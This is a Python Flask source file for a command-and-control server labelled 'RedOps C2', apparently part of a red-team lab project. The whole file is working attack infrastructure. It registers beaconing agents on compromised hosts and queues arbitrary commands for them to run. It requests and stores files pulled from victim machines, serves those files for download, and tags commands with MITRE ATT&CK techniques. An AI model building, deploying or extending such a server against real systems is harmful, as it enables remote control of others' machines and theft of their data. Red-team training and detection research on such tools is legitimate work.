from flask import Flask, request, jsonify, send_file
from datetime import datetime, timedelta
import sys, os, threading, time, base64, io

BASE_DIR = os.path.join(os.path.dirname(__file__), "../..")
sys.path.insert(0, BASE_DIR)
from server.db.models import db, Agent, Task, FileRequest, Notification
from shared.mitre_mapper import tag_command

app = Flask(__name__)
app.config["SQLALCHEMY_DATABASE_URI"] = "sqlite:///" + os.path.join(BASE_DIR, "c2.db")
app.config["SQLALCHEMY_TRACK_MODIFICATIONS"] = False
app.config["SECRET_KEY"] = os.environ.get("C2_SECRET_KEY", "changeme")
db.init_app(app)

DEAD_THRESHOLD_SECONDS = 15

# ── Background monitor ────────────────────────────────────────────────────────
def monitor_agents():
    """Marks agents dead if they stop beaconing"""
    while True:
        time.sleep(5)
        with app.app_context():
            try:
                cutoff      = datetime.utcnow() - timedelta(seconds=DEAD_THRESHOLD_SECONDS)
                dead_agents = Agent.query.filter(
                    Agent.last_seen < cutoff,
                    Agent.status == "active"
                ).all()
                for agent in dead_agents:
                    agent.status = "dead"
                    print(f"[!] Agent {agent.id[:8]} marked dead")
                    db.session.add(Notification(
                        type     = "agent_dead",
                        message  = f"Agent {agent.hostname} ({agent.id[:8]}) went offline",
                        agent_id = agent.id
                    ))
                if dead_agents:
                    db.session.commit()
            except Exception as e:
                print(f"[!] Monitor error: {e}")

# ── Beacon ────────────────────────────────────────────────────────────────────
@app.route("/beacon", methods=["POST"])
def beacon():
    data     = request.get_json()
    agent_id = data.get("id")
    agent    = Agent.query.get(agent_id)

    if not agent:
        agent = Agent(
            id         = agent_id,
            hostname   = data.get("hostname", "unknown"),
            ip_address = request.remote_addr,
            os         = data.get("os", "unknown"),
            username   = data.get("username", "unknown"),
        )
        db.session.add(agent)
        db.session.add(Notification(
            type     = "agent_new",
            message  = f"New agent: {data.get('hostname')} ({agent_id[:8]})",
            agent_id = agent_id
        ))
        print(f"[+] New agent: {agent_id[:8]} | {data.get('hostname')}")

    agent.last_seen = datetime.utcnow()
    agent.status    = "active"

    # Save task result
    task_id = data.get("task_id")
    result  = data.get("result")
    if task_id and result:
        task = Task.query.get(task_id)
        if task:
            task.result       = result
            task.status       = "done"
            task.completed_at = datetime.utcnow()
            db.session.add(Notification(
                type     = "task_done",
                message  = f"Task '{task.command}' done on {agent.hostname}",
                agent_id = agent_id
            ))
            print(f"[+] Task {task_id} done for {agent_id[:8]}")

    # Save file content returned by agent
    file_req_id  = data.get("file_req_id")
    file_content = data.get("file_content")
    if file_req_id and file_content:
        freq = FileRequest.query.get(file_req_id)
        if freq:
            freq.content_b64 = file_content
            freq.status      = "done"
            freq.size_bytes  = len(base64.b64decode(file_content))
            db.session.add(Notification(
                type     = "file_done",
                message  = f"File '{freq.filename}' received from {agent.hostname}",
                agent_id = agent_id
            ))
            print(f"[+] File received: {freq.filename} from {agent_id[:8]}")

    db.session.commit()

    # Serve pending file request first
    pending_freq = FileRequest.query.filter_by(
        agent_id=agent_id, status="pending"
    ).first()
    if pending_freq:
        return jsonify({
            "command":     "file_request",
            "file_req_id": pending_freq.id,
            "path":        pending_freq.path
        })

    # Serve next pending task
    next_task = Task.query.filter_by(
        agent_id=agent_id, status="pending"
    ).order_by(Task.id.asc()).first()
    if next_task:
        print(f"[>] Task {next_task.id} → {agent_id[:8]}: {next_task.command}")
        return jsonify({"task_id": next_task.id, "command": next_task.command})

    return jsonify({"command": "sleep"})

# ── Agents ────────────────────────────────────────────────────────────────────
@app.route("/agents")
def list_agents():
    return jsonify([{
        "id":        a.id,
        "hostname":  a.hostname,
        "ip":        a.ip_address,
        "os":        a.os,
        "user":      a.username,
        "status":    a.status,
        "last_seen": str(a.last_seen)
    } for a in Agent.query.all()])

@app.route("/status/<agent_id>")
def agent_status(agent_id):
    a = Agent.query.get(agent_id)
    if not a:
        return jsonify({"error": "not found"}), 404
    return jsonify({"id": a.id, "status": a.status, "last_seen": str(a.last_seen)})

# ── Tasks ─────────────────────────────────────────────────────────────────────
@app.route("/task", methods=["POST"])
def queue_task():
    data       = request.get_json()
    agent_id   = data.get("agent_id")
    command    = data.get("command")
    tid, tname = tag_command(command)
    task = Task(agent_id=agent_id, command=command, mitre_tag=f"{tid} - {tname}")
    db.session.add(task)
    db.session.commit()
    print(f"[+] Task queued for {agent_id[:8]}: {command} [{tid}]")
    return jsonify({"status": "queued", "task_id": task.id})

@app.route("/tasks/<agent_id>")
def list_tasks(agent_id):
    return jsonify([{
        "id":      t.id,
        "command": t.command,
        "result":  t.result,
        "status":  t.status,
        "mitre":   t.mitre_tag,
        "created": str(t.created_at)
    } for t in Task.query.filter_by(agent_id=agent_id).all()])

# ── File Browser ──────────────────────────────────────────────────────────────
@app.route("/file/request", methods=["POST"])
def request_file():
    data     = request.get_json()
    agent_id = data.get("agent_id")
    path     = data.get("path")
    filename = os.path.basename(path)
    freq     = FileRequest(agent_id=agent_id, path=path, filename=filename)
    db.session.add(freq)
    db.session.commit()
    return jsonify({"status": "requested", "file_req_id": freq.id})

@app.route("/file/list/<agent_id>")
def list_file_requests(agent_id):
    freqs = FileRequest.query.filter_by(agent_id=agent_id).all()
    return jsonify([{
        "id":         f.id,
        "path":       f.path,
        "filename":   f.filename,
        "status":     f.status,
        "size_bytes": f.size_bytes,
        "created":    str(f.created_at)
    } for f in freqs])

@app.route("/file/download/<int:freq_id>")
def download_file(freq_id):
    freq = FileRequest.query.get(freq_id)
    if not freq or not freq.content_b64:
        return jsonify({"error": "File not ready yet"}), 404
    content = base64.b64decode(freq.content_b64)
    return send_file(
        io.BytesIO(content),
        as_attachment=True,
        download_name=freq.filename
    )

# ── Notifications ─────────────────────────────────────────────────────────────
@app.route("/notifications")
def get_notifications():
    notifs = Notification.query.order_by(
        Notification.created_at.desc()
    ).limit(50).all()
    return jsonify([{
        "id":         n.id,
        "type":       n.type,
        "message":    n.message,
        "agent_id":   n.agent_id,
        "seen":       n.seen,
        "created_at": str(n.created_at)
    } for n in notifs])

@app.route("/notifications/unseen_count")
def unseen_count():
    return jsonify({"count": Notification.query.filter_by(seen=False).count()})

@app.route("/notifications/mark_seen", methods=["POST"])
def mark_seen():
    Notification.query.filter_by(seen=False).update({"seen": True})
    db.session.commit()
    return jsonify({"status": "ok"})

# ── Network map data ──────────────────────────────────────────────────────────
@app.route("/network_map")
def network_map():
    """Returns nodes and links for D3.js force graph"""
    agents = Agent.query.all()
    nodes  = [{"id": "C2-Server", "type": "c2", "label": "RedOps C2"}]
    links  = []
    for a in agents:
        nodes.append({
            "id":       a.id,
            "type":     "agent",
            "label":    a.hostname,
            "ip":       a.ip_address,
            "os":       a.os,
            "user":     a.username,
            "status":   a.status,
            "last_seen":str(a.last_seen)
        })
        links.append({
            "source": "C2-Server",
            "target": a.id,
            "status": a.status
        })
    return jsonify({"nodes": nodes, "links": links})

if __name__ == "__main__":
    cert = os.path.join(BASE_DIR, "certs/cert.pem")
    key  = os.path.join(BASE_DIR, "certs/key.pem")
    if not os.path.exists(cert):
        print("[!] Certificate not found — run openssl command from Phase 3")
        sys.exit(1)
    with app.app_context():
        db.create_all()
        print("[*] Database ready")
    monitor = threading.Thread(target=monitor_agents, daemon=True)
    monitor.start()
    print(f"[*] Agent monitor started — dead threshold: {DEAD_THRESHOLD_SECONDS}s")
    print("[*] HTTPS C2 listener on https://0.0.0.0:5443")
    app.run(host="0.0.0.0", port=5443,
            ssl_context=(cert, key), debug=False)
